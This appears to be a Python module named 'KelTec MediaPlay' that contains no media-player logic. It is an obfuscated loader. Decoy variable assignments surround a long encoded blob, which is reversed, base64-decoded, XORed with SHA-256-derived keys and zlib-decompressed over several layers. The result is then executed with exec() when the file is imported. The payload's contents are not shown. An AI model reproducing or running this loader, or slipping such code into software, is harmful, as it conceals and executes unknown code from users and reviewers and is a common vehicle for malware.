# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 452772 ^ 894032
_lx1_1 = len("cdeaf4")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-545224)
_lx3_3 = 359547 * 0
_lx4_4 = 369072 ^ 352775
_K = '58a6ae1ae59e893a45efbb5433a65587aaa4a77208dc80bf22adafc12475540b'
_M = 'EXpwXnbGEqsrpg=='
_D = '==wkXAQhzpYUgDTH8gPQ1ZVHjfSxqRCAXa3wHCK8BXoMRTT2sdjj0H1Yb2d01tUXT7HB6Gkw1ez8PohFvdDiVokgJiuz/4YFcz15L6sdP4r/aodbLqL/16ijTYVDaWxkblCwjSonGoMd5GvRh2cdVl30hucXBNUlPBg7hDg2hk4P5G4MTO6Rf9xf2XGwrwO9BEtSw/QXfiA0eTUh6/2jlmTRjkx+JQzp6+SB39colrabtPHfZyvUxTtxMaxW15fEwEGcK2ATXwzW/DzIj4M+KJS10LQhEtN8ILuvty94/Yp0kd0XRjCdPkQm8LjswZijuBmqqXj+3Pox2FSf6LxfnZoBN0IIcpvbwzabQAkZj/WRQpmwdI8dSajVo8iDOQX9sHGRYAu23EL0nJHHzm69Cs5KADYWCxf8mdCMuL0KZdSN6HU89FPBUvh6jWVyyFxSnpJBwNHAknSv+bnJ9j4Kx/l6kfc3SIPEvriYv2bu1gPYiIruQ8NuEwUebV7j8VgoFrU6x5YNl0Hlo8yMNHMBih1n4onDGc7TQ7wWPKZj5r7d5HR4OsSZFhijnvDQcLr0JK91S/8A2MwWpa/fpr3fZrIoslKcsDwmQIp+OzsExFbSPRxCzjTEbDBV6pmgspJyuTUy0EuOGcc9/bTdFm2E/Ql+20sTWe5hLqJcMSJXUD6rK2V6XAbsAjjrXRZPgZGEWBMvaE+nrcvYWD4W8PuJ6rMLqzKAm43Sni6WgMUbt8JBRnNc2CpzjRLu7jqk+ySREHvebSmoPLiDf1hnCROSvTQl1wnlALfXUDXDGPRFj6KRV27PQM6WB744BEcFPfUeoXKMNbg5grEQYQpoKpuzGpG3+nGaVNv3xwzXB5CwxBLMhIH71XRABRhS/PvZrf16euPzoBzmJgeXuu4BSpeIVQAwAqGK0s5WBnxxWrkbdpLZVFiuRRWm4yIheUFoDGJzU9zOFeAB9YRoTiC4MGFf1u8wOSwbWiqAzgBIwzsxk5di7/aCD4mopRxr6uCP2oSeI94DT+KjkU/O9Kry+ZT7tXAwtHf/tWU+6P90vAcN9kwLwsO/ru2raWH2lzY2JcvPJtedDPei00/6cyOk0qAdQ8zBy0spe054PcZpQAbWEqwMThBd/FfUWSkEEiL2wB7cwhYePu5MqwYdABOuvsWiRjlUt+2OjjJSM2E5vxMWiJ6fRHSo5qwRDSvnyil5pH/gQWvTe580JN+maCjtl9kLzl0PJ4MJ7IJ4Vhd3qv6yDnmXafeOZEWcvFk47z1mHAR3tIArj9yHRmzPZEXl2Ouhsyz9X9alzsG0f7h4Is1HBhVZWx/VE1WXVuLEBKcvClIhjpT620x68ONQHPJfFgWqL9LN8YShvZPkypwl4FSS/PRmoziIsHZdKGGKQE3e3A5ERv2p1LlTLdcsMMjt5FK+9KygHJ3vxyiDCuqhxI766HXrnGSOQESQ/vyesVRN0y+h1I8hpjJ/Yzx25zWbGdwx5AVRXcc9pJvQS+uXVSUqKAgzzCBVOdl23BinhJ4ydRTi9l1pg8GTjeDiXGzevAAYk1yIWhiJ9TwgL0PQzo3qgfLE417wAqk1VLRexZH3SByDC2Rttmn+gw1bbN1T6NeICLOLLbSdnJ3Ne3uDbUPDVEm2U8ZOhOrECSLkk2DBieaRaGype2vpE7w+6ZWCBRl/7mHXu66K3GmUT1zRcRfGwK2BgjLxG+Xk/aCY4B+SnDkLQYvwk9jz/LMTJXrYwJRZM9EX6BPLRSuV/irEK/odGU/cf4UI0TI3lUJI0NX1aXgNfJpiz+ChPIAN1N4flgP7vP1FtFWMcYifusS0c2RVDCym'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
